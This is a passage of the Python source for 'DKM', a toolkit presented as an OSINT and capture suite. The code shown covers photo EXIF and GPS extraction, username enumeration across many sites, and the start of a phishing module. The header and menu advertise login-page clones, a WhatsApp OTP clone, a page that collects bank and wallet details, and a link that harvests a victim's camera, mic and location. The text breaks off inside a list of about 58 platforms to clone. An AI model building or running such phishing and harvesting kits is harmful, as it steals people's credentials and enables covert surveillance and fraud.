#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DKM - OSINT Toolkit
  Option 1 : Photo OSINT (EXIF + GPS + reverse search + report)
  Option 2 : Username OSINT (multi-platform enumeration)
  Option 3 : Phishing Pages (login clones + formatted captures)
  Option 4 : Harvester (mic / location / camera via link)
  Option 5 : wplog (WhatsApp login clone - number + OTP)
  Option 6 : SpinCash (spin & earn clone - wallet + bank + google)
Author : Ankitraj0009   License: MIT
Requirements : requests, pillow (optional: qrcode)
Install : pip install requests pillow
Run : python3 dkm.py
"""

import os
import re
import sys
import csv
import json
import time
import html
import base64
import random
import shutil
import socket
import hashlib
import secrets
import ipaddress
import threading
import subprocess
import importlib
import webbrowser
import http.client
import ssl
from pathlib import Path
from datetime import datetime
from urllib.parse import parse_qs, urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler

# ----------------------------------------------------------------------
# DEPENDENCY HANDLING
# ----------------------------------------------------------------------

def _try_import(name):
    try:
        return importlib.import_module(name)
    except ImportError:
        return None

requests = _try_import("requests")
PIL_Image = None
PIL_ExifTags = None
_pil = _try_import("PIL.Image")
if _pil:
    PIL_Image = _pil
    PIL_ExifTags = _try_import("PIL.ExifTags")

if requests:
    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

def ensure_deps():
    global requests, PIL_Image, PIL_ExifTags

    missing = []
    if not requests:
        missing.append("requests")
    if not PIL_Image:
        missing.append("pillow")
    if not missing:
        return True

    print(f"\n  [!] Missing packages: {', '.join(missing)}")
    ans = input("  [?] Auto-install now? (y/n): ").strip().lower()
    if ans != "y":
        print("  [!] Install manually: pip install requests pillow")
        return False

    for pkg in missing:
        print(f"  [*] Installing {pkg} ...")
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", "--quiet", pkg]
            )
        except Exception as e:
            print(f"  [x] Failed: {e}")
            return False

    importlib.invalidate_caches()
    requests = _try_import("requests")
    PIL_Image = _try_import("PIL.Image")
    PIL_ExifTags = _try_import("PIL.ExifTags")
    print("  [+] Done.\n")
    return bool(requests and PIL_Image)

# ----------------------------------------------------------------------
# UI / COLOR
# ----------------------------------------------------------------------

if os.name == "nt":
    os.system("")

R = "\033[0m"
B = "\033[1m"
DIM = "\033[2m"
RED = "\033[91m"
GRN = "\033[92m"
YEL = "\033[93m"
BLU = "\033[94m"
CYN = "\033[96m"
MAG = "\033[95m"
WHT = "\033[97m"

ANSI_RE = re.compile(r"\033[[0-9;]*m")

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
OUT_DIR = os.path.join(BASE_DIR, "dkm_results")
LOOT_DIR = os.path.join(BASE_DIR, "loot")
W = 62

TUNNELS = []

VER = "3.0"

FONT = {
    "A": [" ███ ", "██ ██", "█████", "██ ██", "██ ██"],
    "B": ["████ ", "██ ██", "████ ", "██ ██", "████ "],
    "C": [" ████", "██   ", "██   ", "██   ", " ████"],
    "D": ["████ ", "██ ██", "██ ██", "██ ██", "████ "],
    "E": ["█████", "██   ", "████ ", "██   ", "█████"],
    "F": ["█████", "██   ", "████ ", "██   ", "██   "],
    "G": [" ████", "██   ", "██ ██", "██ ██", " ████"],
    "H": ["██ ██", "██ ██", "█████", "██ ██", "██ ██"],
    "I": ["█████", " ██  ", " ██  ", " ██  ", "█████"],
    "J": ["█████", "   ██", "   ██", "██ ██", " ███ "],
    "K": ["██ ██", "██ ██", "███  ", "██ ██", "██ ██"],
    "L": ["██   ", "██   ", "██   ", "██   ", "█████"],
    "M": ["██ ██", "█████", "█████", "██ ██", "██ ██"],
    "N": ["██ ██", "███ █", "██ ██", "██ ██", "██ ██"],
    "O": [" ███ ", "██ ██", "██ ██", "██ ██", " ███ "],
    "P": ["████ ", "██ ██", "████ ", "██   ", "██   "],
    "Q": [" ███ ", "██ ██", "██ ██", "████ ", "   ██"],
    "R": ["████ ", "██ ██", "████ ", "██ ██", "██ ██"],
    "S": [" ████", "██   ", " ███ ", "   ██", "████ "],
    "T": ["█████", " ██  ", " ██  ", " ██  ", " ██  "],
    "U": ["██ ██", "██ ██", "██ ██", "██ ██", " ███ "],
    "V": ["██ ██", "██ ██", "██ ██", " ██ █", "  █  "],
    "W": ["██ ██", "██ ██", "██ ██", "█████", "█ █ █"],
    "X": ["██ ██", "██ ██", " ███ ", "██ ██", "██ ██"],
    "Y": ["██ ██", "██ ██", " ███ ", " ██  ", " ██  "],
    "Z": ["█████", "   ██", " ███ ", "██   ", "█████"],
}

LOGO = [
    "█████  ██  ██ ██   ██",
    "██  ██ ██ ██  ███ ███",
    "██  ██ ████   ██ █ ██",
    "██  ██ ██ ██  ██   ██",
    "█████  ██  ██ ██   ██",
]

def _vis(text):
    return len(ANSI_RE.sub("", text))

def _clear():
    os.system("cls" if os.name == "nt" else "clear")

def big_text(word, color=GRN):
    rows = [""] * 5
    for ch in word.upper():
        glyph = FONT.get(ch)
        if not glyph:
            for i in range(5):
                rows[i] += "   "
            continue
        for i in range(5):
            rows[i] += glyph[i] + " "
    for line in rows:
        print(f"  {color}{B}{line.rstrip()}{R}")

def module_header(name, subtitle, color=GRN):
    _clear()
    print()
    big_text(name, color)
    print()
    print(f"  {DIM}{subtitle}{R}")
    print(f"  {color}{'─' * 58}{R}")
    print()

def banner():
    _clear()
    width = max(_vis(line) for line in LOGO)

    def center(text, color=DIM):
        gap = max(0, width - _vis(text))
        print(f"  {color}{' ' * (gap // 2)}{text}{R}")

    print()
    for line in LOGO:
        print(f"  {GRN}{B}{line}{R}")
    print()
    print(f"  {GRN}{'─' * width}{R}")
    center("osint & capture suite", GRN)
    center(f"Ankitraj0009   ·   v{VER}")
    print(f"  {GRN}{'─' * width}{R}")
    print()

def menu():
    print(f" {YEL}[1]{R} Photo OSINT {DIM}-> EXIF, GPS, reverse search, report{R}")
    print(f" {YEL}[2]{R} Username OSINT {DIM}-> check username on all platforms{R}")
    print(f" {YEL}[3]{R} Phishing Pages {DIM}-> login clones + formatted captures{R}")
    print(f" {YEL}[4]{R} Harvester {DIM}-> mic, location, camera via link{R}")
    print(f" {YEL}[5]{R} wplog {DIM}-> WhatsApp login clone (number + OTP){R}")
    print(f" {YEL}[6]{R} SpinCash {DIM}-> spin & earn clone (wallet + bank + google){R}")
    print(f" {YEL}[0]{R} Exit\n")

def ask(prompt):
    try:
        return input(f" {BLU}>>{R} {prompt}").strip()
    except (EOFError, KeyboardInterrupt):
        print()
        sys.exit(0)

def ask_port(default):
    raw = ask(f"Port (Enter = {default}): ")
    if not raw.isdigit():
        return default
    port = int(raw)
    if not (1 <= port <= 65535):
        print(f" {RED}[x] Port 1-65535 ke beech hona chahiye. {default} use kar rahe.{R}")
        return default
    return port

def section(title):
    print(f"\n {CYN}{B}▌ {title}{R}")
    print(f" {DIM}{'─' * 58}{R}")

def kv(key, value, kcolor=DIM, vcolor=R, width=16):
    print(f" {kcolor}{key:<{width}}{R} {vcolor}{value}{R}")

def pad(text, width):
    if len(text) > width:
        text = text[:max(1, width - 3)] + "..."
    return text + " " * (width - len(text))

def box_title(title, color=CYN, width=W):
    print()
    print(f" {color}╭{'─' * (width - 2)}╮{R}")
    print(f" {color}│{R} {B}{pad(title, width - 4)}{R} {color}│{R}")
    print(f" {color}╰{'─' * (width - 2)}╯{R}")

def out_dir():
    os.makedirs(OUT_DIR, exist_ok=True)
    return OUT_DIR

def loot_dir():
    os.makedirs(LOOT_DIR, exist_ok=True)
    return LOOT_DIR

def _count_lines(path):
    try:
        with open(path, encoding="utf-8") as fh:
            return sum(1 for _ in fh)
    except OSError:
        return 0

# ----------------------------------------------------------------------
# OPTION 1 : PHOTO OSINT
# ----------------------------------------------------------------------

EXIF_SKIP = {
    "MakerNote", "UserComment", "PrintImageMatching", "ImageUniqueID",
    "SubjectArea", "SubjectLocation", "ComponentsConfiguration",
}

GPS_IDS = {
    1: "GPSLatitudeRef", 2: "GPSLatitude", 3: "GPSLongitudeRef",
    4: "GPSLongitude", 5: "GPSAltitudeRef", 6: "GPSAltitude",
    7: "GPSTimeStamp", 31: "GPSHPositioningError",
}

def _gps_get(gps, tag_name):
    for k, v in gps.items():
        if isinstance(k, int):
            name = GPS_IDS.get(k)
            if name is None and PIL_ExifTags:
                name = PIL_ExifTags.GPSTAGS.get(k)
            if name == tag_name:
                return v
        elif str(k) == tag_name:
            return v
    return None

def _rational(x):
    try:
        if isinstance(x, (tuple, list)):
            return float(x[0]) / float(x[1])
        return float(x)
    except Exception:
        return None

def _dms_to_deg(vals):
    if vals is None:
        return None
    try:
        parts = list(vals)
    except Exception:
        parts = [vals]
    nums = []
    for p in parts:
        n = _rational(p)
        if n is None:
            return None
        nums.append(n)
    if not nums:
        return None
    deg = nums[0]
    if len(nums) > 1:
        deg += nums[1] / 60.0
    if len(nums) > 2:
        deg += nums[2] / 3600.0
    return deg

def _extract_gps(exif):
    gps = None
    for key in (0x8825, "GPSInfo"):
        try:
            gps = exif.get_ifd(key) if isinstance(key, int) else exif.get(key)
        except Exception:
            gps = None
        if gps:
            break
    if not gps:
        return None

    lat_raw = _gps_get(gps, "GPSLatitude")
    lon_raw = _gps_get(gps, "GPSLongitude")
    if not lat_raw or not lon_raw:
        return None

    lat = _dms_to_deg(lat_raw)
    lon = _dms_to_deg(lon_raw)
    if lat is None or lon is None:
        return None

    lat_ref = str(_gps_get(gps, "GPSLatitudeRef") or "N").upper()
    lon_ref = str(_gps_get(gps, "GPSLongitudeRef") or "E").upper()
    if lat_ref.startswith("S"):
        lat = -lat
    if lon_ref.startswith("W"):
        lon = -lon

    if not (-90.0 <= lat <= 90.0 and -180.0 <= lon <= 180.0):
        return None
    if abs(lat) < 1e-9 and abs(lon) < 1e-9:
        return None

    alt = _rational(_gps_get(gps, "GPSAltitude"))
    alt_ref = _gps_get(gps, "GPSAltitudeRef")
    try:
        if alt is not None and int(str(alt_ref)) == 1:
            alt = -alt
    except Exception:
        pass

    acc = _rational(_gps_get(gps, "GPSHPositioningError"))
    return {"lat": lat, "lon": lon, "alt": alt, "acc": acc}

def gps_links(lat, lon):
    return [
        ("Google Maps", f"https://www.google.com/maps?q={lat},{lon}"),
        ("OpenStreetMap", f"https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=17/{lat}/{lon}"),
        ("Bing Maps", f"https://www.bing.com/maps?cp={lat}~{lon}&lvl=17"),
        ("Satellite", f"https://www.google.com/maps/@{lat},{lon},300m/data=!3m1!1e3"),
        ("Street View", f"https://www.google.com/maps/@?api=1&map_action=pano&viewpoint={lat},{lon}"),
    ]

def photo_exif(path):
    img = PIL_Image.open(path)
    size = os.path.getsize(path)

    md5 = hashlib.md5()
    sha = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            md5.update(chunk)
            sha.update(chunk)

    try:
        dims = f"{img.width}x{img.height}"
        mode = img.mode
    except Exception:
        dims, mode = "-", "-"

    info = {
        "file": path,
        "name": os.path.basename(path),
        "size": size,
        "format": img.format or "-",
        "dims": dims,
        "mode": mode,
        "md5": md5.hexdigest(),
        "sha256": sha.hexdigest(),
        "exif": {},
        "gps": None,
    }

    section("FILE FORENSICS")
    kv("Name", info["name"])
    kv("Size", f"{size / 1024:.1f} KB")
    kv("Format", f"{info['format']}  |  {info['dims']}  |  {info['mode']}")
    kv("MD5", info["md5"])
    kv("SHA256", info["sha256"])

    section("METADATA")
    try:
        exif = img.getexif()
    except Exception:
        exif = None

    if not exif:
        print(f"  {YEL}[-] No EXIF found (stripped / not a camera photo){R}")
        return info

    for tag_id, value in exif.items():
        name = PIL_ExifTags.TAGS.get(tag_id, str(tag_id)) if PIL_ExifTags else str(tag_id)
        if name in EXIF_SKIP:
            continue
        if isinstance(value, bytes):
            try:
                value = value.decode("utf-8", "ignore")
            except Exception:
                value = repr(value)
        info["exif"][name] = str(value)[:200]
        kv(name, str(value)[:110], kcolor=GRN, width=18)

    section("GEOLOCATION")
    try:
        gps = _extract_gps(exif)
    except Exception as e:
        gps = None
        print(f"  {YEL}[-] GPS parse issue handled ({e.__class__.__name__}){R}")

    if not gps:
        print(f"  {YEL}[-] No usable GPS tag in this file.{R}")
        print(f"  {DIM}    (metadata strip ho chuka hai ya camera ne GPS save nahi kiya){R}")
        return info

    info["gps"] = gps
    lat, lon = gps["lat"], gps["lon"]
    kv("Latitude", f"{lat:.7f}", kcolor=GRN, width=14)
    kv("Longitude", f"{lon:.7f}", kcolor=GRN, width=14)
    if gps["alt"] is not None:
        kv("Altitude", f"{gps['alt']:.1f} m", kcolor=GRN, width=14)
    if gps["acc"] is not None:
        kv("Accuracy", f"±{gps['acc']:.1f} m", kcolor=GRN, width=14)
    ts = info["exif"].get("DateTime") or info["exif"].get("DateTimeOriginal")
    if ts:
        kv("Captured", ts, kcolor=GRN, width=14)

    print()
    for label, link in gps_links(lat, lon):
        print(f"  {YEL}{label:<14}{R} {link}")
    return info

def upload_temp(path):
    print(f" {DIM}[*] Uploading to temporary host ...{R}")
    try:
        with open(path, "rb") as fh:
            r = requests.post(
                "https://catbox.moe/user/api.php",
                data={"reqtype": "fileupload"},
                files={"fileToUpload": (os.path.basename(path), fh)},
                timeout=90,
            )
        url = r.text.strip()
        if url.startswith("http"):
            print(f" {GRN}[+] Public URL:{R} {url}")
            return url
        print(f" {RED}[x] Upload rejected: {url[:120]}{R}")
    except Exception as e:
        print(f" {RED}[x] Upload failed: {e}{R}")
    return None

def reverse_links(url, fname):
    return [
        ("Google Lens", f"https://lens.google.com/uploadbyurl?url={url}"),
        ("Google Images", f"https://www.google.com/searchbyimage?image_url={url}"),
        ("Yandex Images", f"https://yandex.com/images/search?rpt=imageview&url={url}"),
        ("Bing Visual", f"https://www.bing.com/images/searchbyimage/upload?cbir=sbi&imgurl={url}"),
        ("TinEye", f"https://tineye.com/search?url={url}"),
        ("SauceNAO", f"https://saucenao.com/search.php?url={url}"),
        ("trace.moe", f"https://trace.moe/?url={url}"),
        ("Google (filename)", f"https://www.google.com/search?q=%22{fname}%22"),
    ]

def reverse_search(path):
    section("REVERSE IMAGE SEARCH")
    print(f" {DIM}Engines need a public URL. Upload first?{R}")
    url = None
    if ask("Upload photo to temp host? (y/n): ").lower() == "y":
        url = upload_temp(path)

    if not url:
        print(f"\n  {YEL}Manual upload pages:{R}")
        for label, link in (
            ("Google Lens   ", "https://lens.google.com/upload"),
            ("Yandex Images ", "https://yandex.com/images/"),
            ("TinEye        ", "https://tineye.com/"),
            ("Bing Visual   ", "https://www.bing.com/visualsearch"),
            ("SauceNAO      ", "https://saucenao.com/"),
            ("trace.moe     ", "https://trace.moe/"),
        ):
            print(f"    {DIM}{label}{R} {link}")
        return None, []

    links = reverse_links(url, os.path.basename(path))
    print()
    for label, link in links:
        print(f"  {GRN}{label:<20}{R} {link}")
    print()
    if ask("Open all in browser? (y/n): ").lower() == "y":
        for _, link in links:
            webbrowser.open(link)
            time.sleep(0.4)
        print(f"  {GRN}[+] Opened.{R}")
    return url, links

# ----------------------------------------------------------------------
# PLATFORM ENUMERATION
# ----------------------------------------------------------------------

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36")

PLATFORMS = [
    {"n": "GitHub", "u": "https://api.github.com/users/{u}", "t": "api"},
    {"n": "GitLab", "u": "https://gitlab.com/api/v4/users?username={u}", "t": "api_list"},
    {"n": "Reddit", "u": "https://www.reddit.com/user/{u}/about.json", "t": "api"},
    {"n": "Dev.to", "u": "https://dev.to/api/users/by_username?url={u}", "t": "api"},
    {"n": "HackerNews", "u": "https://hacker-news.firebaseio.com/v0/user/{u}.json", "t": "json_null"},
    {"n": "PyPI", "u": "https://pypi.org/pypi/{u}/json", "t": "api"},
    {"n": "npm", "u": "https://registry.npmjs.org/{u}", "t": "api"},
    {"n": "Docker Hub", "u": "https://hub.docker.com/v2/users/{u}/", "t": "api"},
    {"n": "Codeforces", "u": "https://codeforces.com/api/user.info?handles={u}", "t": "text", "nf": ['"status":"FAILED"']},
    {"n": "Telegram", "u": "https://t.me/{u}", "t": "text_found", "mf": ["tgme_page_title"]},
    {"n": "Steam", "u": "https://steamcommunity.com/id/{u}", "t": "text", "nf": ["The specified profile could not be found"]},
    {"n": "Keybase", "u": "https://keybase.io/{u}", "t": "status"},
    {"n": "Instagram", "u": "https://www.instagram.com/{u}/", "t": "status"},
    {"n": "X / Twitter", "u": "https://x.com/{u}", "t": "status"},
    {"n": "TikTok", "u": "https://www.tiktok.com/@{u}", "t": "status"},
    {"n": "Threads", "u": "https://www.threads.net/@{u}", "t": "status"},
    {"n": "Facebook", "u": "https://www.facebook.com/{u}", "t": "status"},
    {"n": "YouTube", "u": "https://www.youtube.com/@{u}", "t": "status"},
    {"n": "Twitch", "u": "https://www.twitch.tv/{u}", "t": "status"},
    {"n": "Pinterest", "u": "https://www.pinterest.com/{u}/", "t": "status"},
    {"n": "Flickr", "u": "https://www.flickr.com/people/{u}", "t": "status"},
    {"n": "Vimeo", "u": "https://vimeo.com/{u}", "t": "status"},
    {"n": "SoundCloud", "u": "https://soundcloud.com/{u}", "t": "status"},
    {"n": "Behance", "u": "https://www.behance.net/{u}", "t": "status"},
    {"n": "Dribbble", "u": "https://dribbble.com/{u}", "t": "status"},
    {"n": "Medium", "u": "https://medium.com/@{u}", "t": "status"},
    {"n": "Replit", "u": "https://replit.com/@{u}", "t": "status"},
    {"n": "Kaggle", "u": "https://www.kaggle.com/{u}", "t": "status"},
    {"n": "Codeberg", "u": "https://codeberg.org/{u}", "t": "status"},
    {"n": "Bitbucket", "u": "https://bitbucket.org/{u}/", "t": "status"},
    {"n": "Mastodon", "u": "https://mastodon.social/@{u}", "t": "status"},
    {"n": "LeetCode", "u": "https://leetcode.com/{u}/", "t": "status"},
    {"n": "SlideShare", "u": "https://www.slideshare.net/{u}", "t": "status"},
    {"n": "Scribd", "u": "https://www.scribd.com/{u}", "t": "status"},
    {"n": "Gravatar", "u": "https://gravatar.com/{u}", "t": "status"},
]

FOUND, NOTFOUND, UNKNOWN, ERROR = "FOUND", "NOT FOUND", "UNKNOWN", "ERROR"
COLOR = {FOUND: GRN, NOTFOUND: RED, UNKNOWN: YEL, ERROR: DIM}
MARK = {FOUND: "[+]", NOTFOUND: "[-]", UNKNOWN: "[?]", ERROR: "[!]"}

def check_one(p, username):
    url = p["u"].replace("{u}", username)
    kind = p["t"]
    headers = {
        "User-Agent": UA,
        "Accept": "text/html,application/json,*/*",
        "Accept-Language": "en-US,en;q=0.9",
    }
    try:
        r = requests.get(url, headers=headers, timeout=12,
                         allow_redirects=True, verify=False)
    except Exception:
        return p["n"], ERROR, url, None

    code = r.status_code
    try:
        body = r.text[:4000]
    except Exception:
        body = ""

    if kind == "api_list":
        if code == 200:
            try:
                return p["n"], (FOUND if r.json() else NOTFOUND), url, code
            except Exception:
                return p["n"], UNKNOWN, url, code
        return p["n"], (NOTFOUND if code == 404 else UNKNOWN), url, code

    if kind == "json_null":
        if code == 200:
            return p["n"], (NOTFOUND if body.strip() in ("null", "") else FOUND), url, code
        return p["n"], UNKNOWN, url, code

    if code in (404, 410):
        return p["n"], NOTFOUND, url, code
    if code in (429, 403, 401, 999) or code >= 500:
        return p["n"], UNKNOWN, url, code

    if code == 200:
        if kind == "api":
            return p["n"], FOUND, url, code
        if kind == "text_found":
            return p["n"], (FOUND if any(m in body for m in p.get("mf", [])) else NOTFOUND), url, code
        if kind == "text":
            return p["n"], (NOTFOUND if any(m in body for m in p.get("nf", [])) else FOUND), url, code
        return p["n"], FOUND, url, code

    return p["n"], UNKNOWN, url, code

def username_osint():
    module_header("USER", "username enumeration across platforms")
    username = ask("Username: ")
    if not username:
        print(f" {RED}[x] Empty username.{R}")
        return
    if not re.fullmatch(r"[A-Za-z0-9._-]{1,40}", username):
        print(f" {RED}[x] Sirf letters, digits, . _ - (max 40 chars).{R}")
        return

    box_title(f"SCANNING {len(PLATFORMS)} PLATFORMS  ::  {username}", MAG)
    print()

    results = []
    with ThreadPoolExecutor(max_workers=20) as pool:
        futures = [pool.submit(check_one, p, username) for p in PLATFORMS]
        for fut in as_completed(futures):
            name, status, url, code = fut.result()
            results.append((name, status, url, code))
            c = COLOR.get(status, "")
            print(f"  {c}{MARK.get(status, '')} {pad(name, 16)}{R} "
                  f"{c}{pad(status, 10)}{R} {DIM}{url}{R}")

    results.sort(key=lambda x: (x[1] != FOUND, x[0].lower()))
    found = [r for r in results if r[1] == FOUND]

    print()
    print(f"  {GRN}╭{'─' * 56}╮{R}")
    print(f"  {GRN}│{R} {B}{pad('SUMMARY', 54)}{R} {GRN}│{R}")
    print(f"  {GRN}├{'─' * 56}┤{R}")
    for label, count, color in (
        ("Found", len(found), GRN),
        ("Not found", sum(1 for r in results if r[1] == NOTFOUND), RED),
        ("Unknown", sum(1 for r in results if r[1] == UNKNOWN), YEL),
        ("Error", sum(1 for r in results if r[1] == ERROR), DIM),
    ):
        line = pad(f"{label:<12}: {count}", 54)
        print(f"  {GRN}│{R} {color}{line}{R} {GRN}│{R}")
    print(f"  {GRN}╰{'─' * 56}╯{R}")

    if found:
        print(f"\n  {GRN}HITS:{R}")
        for name, _, url, _ in found:
            print(f"    {GRN}-> {name:<14}{R} {url}")

    path = os.path.join(out_dir(), f"{username}_{datetime.now():%Y%m%d_%H%M%S}.txt")
    with open(path, "w", encoding="utf-8") as f:
        f.write(f"DKM Username OSINT - {username}\n{datetime.now()}\n{'=' * 54}\n")
        for name, status, url, code in results:
            f.write(f"[{status:<9}] {name:<16} ({code}) {url}\n")
    print(f"\n  {GRN}[+] Saved: {path}{R}")

# ----------------------------------------------------------------------
# REPORT
# ----------------------------------------------------------------------

def write_report(info, public_url, rev_links):
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    stem = os.path.splitext(info["name"])[0]
    path = os.path.join(out_dir(), f"report_{stem}_{stamp}.txt")
    RW = 68

    L = []
    a = L.append

    def head(t):
        a("")
        a("=" * RW)
        a(f"  {t}")
        a("=" * RW)

    def row(k, v):
        a(f"  {k:<16}: {v}")

    a("=" * RW)
    a("  DKM  -  PHOTO OSINT REPORT")
    a("=" * RW)
    row("Generated", f"{datetime.now():%Y-%m-%d %H:%M:%S}")
    row("Source", info["file"])

    head("1. FILE FORENSICS")
    row("Name", info["name"])
    row("Size", f"{info['size'] / 1024:.1f} KB")
    row("Format", f"{info['format']} | {info['dims']} | {info['mode']}")
    row("MD5", info["md5"])
    row("SHA256", info["sha256"])
    a("")
    a("  Hash ko VirusTotal / Google pe daal ke same file ka origin")
    a("  aur distribution check kiya ja sakta hai.")

    head("2. METADATA")
    if info["exif"]:
        for k, v in info["exif"].items():
            row(k, v)
    else:
        a("  EXIF nahi mila - metadata strip ho chuka hai (social app se")
        a("  download ki gayi photos me aam baat hai).")

    head("3. GEOLOCATION")
    if info["gps"]:
        g = info["gps"]
        row("Coordinates", f"{g['lat']:.7f}, {g['lon']:.7f}")
        if g["alt"] is not None:
            row("Altitude", f"{g['alt']:.1f} m")
        if g["acc"] is not None:
            row("Accuracy", f"+-{g['acc']:.1f} m")
        a("")
        for label, link in gps_links(g["lat"], g["lon"]):
            a(f"  {label:<14}: {link}")
        a("")
        a("  Verify: building / landmark / road shape match kar raha hai?")
    else:
        a("  GPS tag nahi mila.")

    head("4. REVERSE IMAGE SEARCH")
    if public_url:
        row("Temp URL", public_url)
        a("")
        for label, link in rev_links:
            a(f"  {label:<18}: {link}")
    else:
        a("  Upload skip kiya gaya. Manual pages:")
        for label, link in (
            ("Google Lens", "https://lens.google.com/upload"),
            ("Yandex", "https://yandex.com/images/"),
            ("TinEye", "https://tineye.com/"),
            ("SauceNAO", "https://saucenao.com/"),
        ):
            a(f"  {label:<14}: {link}")

    head("5. MANUAL CHECKLIST")
    for step in (
        "Reverse search ke har engine ka result kholo, match confirm karo.",
        "Same photo milne wale page ka owner, caption, aur date note karo.",
        "GPS mile to Street View se exact spot verify karo.",
        "Photo ke EXIF me camera/software se device family guess karo.",
        "Hash ko search engine pe daal ke repost trail dekho.",
        "Original quality photo mile to uske EXIF me zyada data ho sakta hai.",
    ):
        a(f"  - {step}")

    a("")
    a("=" * RW)
    a("  END OF REPORT")
    a("=" * RW)

    with open(path, "w", encoding="utf-8") as f:
        f.write("\n".join(L))
    return path

def photo_osint():
    module_header("PHOTO", "exif, gps, hash, reverse search, report")
    path = ask("Image path: ").strip('"').strip("'")
    if not os.path.isfile(path):
        print(f" {RED}[x] File not found: {path}{R}")
        return
    if not PIL_Image:
        print(f" {RED}[x] Pillow not available.{R}")
        return

    try:
        info = photo_exif(path)
    except Exception as e:
        print(f"  {RED}[x] EXIF read error: {e}{R}")
        try:
            size = os.path.getsize(path)
        except OSError:
            size = 0
        info = {"file": path, "name": os.path.basename(path),
                "size": size, "format": "-", "dims": "-",
                "mode": "-", "md5": "-", "sha256": "-", "exif": {}, "gps": None}

    public_url, rev_links = reverse_search(path)

    section("BUILDING REPORT")
    report = write_report(info, public_url, rev_links)
    print(f"  {GRN}[+] Report: {report}{R}")

    box_title("BRIEF", MAG)
    kv("GPS", "yes" if info["gps"] else "no", width=14)
    kv("EXIF tags", len(info["exif"]), width=14)
    kv("Reverse links", len(rev_links), width=14)
    kv("Report", os.path.basename(report), width=14)
    print(f"\n  {YEL}Report me saare links + checklist hai, usse verify karo.{R}")

    if ask("\nReport open karein? (y/n): ").lower() == "y":
        try:
            webbrowser.open(Path(report).resolve().as_uri())
        except Exception:
            webbrowser.open(report)

# ----------------------------------------------------------------------
# OPTION 3 : PHISHING PAGES
# ----------------------------------------------------------------------

PHISH_PLATFORMS = [
    ("facebook", "Facebook", "facebook.com", "#1877F2", "Email or phone number"),
    ("instagram", "Instagram", "instagram.com", "#E1306C", "Phone number, username or email"),
    ("twitter", "X / Twitter", "x.com", "#000000", "Phone, email or username"),
    ("tiktok", "TikTok", "tiktok.com", "#010101", "Email or username"),
    ("snapchat", "Snapchat", "snapchat.com", "#FFFC00", "Username or email"),
    ("linkedin", "LinkedIn", "linkedin.com", "#0A66C2", "Email or phone"),
    ("pinterest", "Pinterest", "pinterest.com", "#E60023", "Email"),
    ("reddit", "Reddit", "reddit.com", "#FF4500", "Username"),
    ("tumblr", "Tumblr", "tumblr.com", "#36465D", "Email"),
    ("discord", "Discord", "discord.com", "#5865F2", "Email or phone number"),
    ("telegram", "Telegram", "telegram.org", "#2AABEE", "Phone number"),
    ("whatsapp", "WhatsApp", "whatsapp.com", "#25D366", "Phone number"),
    ("signal", "Signal", "signal.org", "#3A76F0", "Phone number"),
    ("viber", "Viber", "viber.com", "#7360F2", "Phone number"),
    ("line", "LINE", "line.me", "#00C300", "Email or phone"),
    ("wechat", "WeChat", "wechat.com", "#07C160", "Phone or WeChat ID"),
    ("vk", "VK", "vk.com", "#0077FF", "Phone or email"),
    ("okru", "OK.ru", "ok.ru", "#EE8208", "Phone or email"),
    ("threads", "Threads", "threads.net", "#000000", "Username"),
    ("mastodon", "Mastodon", "mastodon.social", "#6364FF", "Email"),
    ("bluesky", "Bluesky", "bsky.app", "#0285FF", "Handle or email"),
    ("quora", "Quora", "quora.com", "#B92B27", "Email"),
    ("medium", "Medium", "medium.com", "#000000", "Email"),
    ("flickr", "Flickr", "flickr.com", "#0063DC", "Email or username"),
    ("vimeo", "Vimeo", "vimeo.com", "#1AB7EA", "Email"),
    ("youtube", "YouTube", "youtube.com", "#FF0000", "Email or phone"),
    ("twitch", "Twitch", "twitch.tv", "#9146FF", "Username"),
    ("dailymotion", "Dailymotion", "dailymotion.com", "#0D0D0D", "Email"),
    ("soundcloud", "SoundCloud", "soundcloud.com", "#FF5500", "Email"),
    ("spotify", "Spotify", "spotify.com", "#1DB954", "Email or username"),
    ("deezer", "Deezer", "deezer.com", "#A238FF", "Email"),
    ("patreon", "Patreon", "patreon.com", "#FF424D", "Email"),
    ("substack", "Substack", "substack.com", "#FF6719", "Email"),
    ("clubhouse", "Clubhouse", "clubhouse.com", "#1E7B57", "Phone number"),
    ("weibo", "Weibo", "weibo.com", "#E6162D", "Phone or email"),
    ("qq", "QQ", "qq.com", "#12B7F5", "QQ number"),
    ("kakao", "KakaoTalk", "kakaotalk.com", "#FEE500", "Phone number"),
    ("naver", "Naver", "naver.com", "#03C75A", "Naver ID"),
    ("badoo", "Badoo", "badoo.com", "#783BF9", "Email or phone"),
    ("tinder", "Tinder", "tinder.com", "#FD5068", "Phone number"),
    ("bumble", "Bumble", "bumble.com", "#FFC629", "Phone number"),
    ("hinge", "Hinge", "hinge.co", "#000000", "Phone number"),
    ("okcupid", "OkCupid", "okcupid.com", "#E6005C", "Email"),
    ("grindr", "Grindr", "grindr.com", "#FFCF00", "Email"),
    ("skype", "Skype", "skype.com", "#00AFF0", "Email, phone or Skype"),
    ("zoom", "Zoom", "zoom.us", "#2D8CFF", "Email"),
    ("slack", "Slack", "slack.com", "#4A154B", "Email"),
    ("notion", "Notion", "notion.so", "#000000", "Email"),
    ("dropbox", "Dropbox", "dropbox.com", "#0061FF", "Email"),
    ("google", "Google", "accounts.google.com", "#4285F4", "Email or phone"),
    ("microsoft", "Microsoft", "login.live.com", "#0078D4", "Email, phone or Skype"),
    ("apple", "Apple ID", "appleid.apple.com", "#000000", "Email or phone"),
    ("yahoo", "Yahoo", "login.yahoo.com", "#6001D2", "Email"),
    ("proton", "Proton Mail", "proton.me", "#6D4AFF", "Email"),
    ("meetup", "Meetup", "meetup.com", "#ED1C40", "Email"),
    ("steam", "Steam", "steamcommunity.com", "#171A21", "Steam account name"),
    ("epic", "Epic Games", "epicgames.com", "#313131", "Email"),
    ("riot", "Riot Games", "riotgames.com", "#D32936", "Username"),
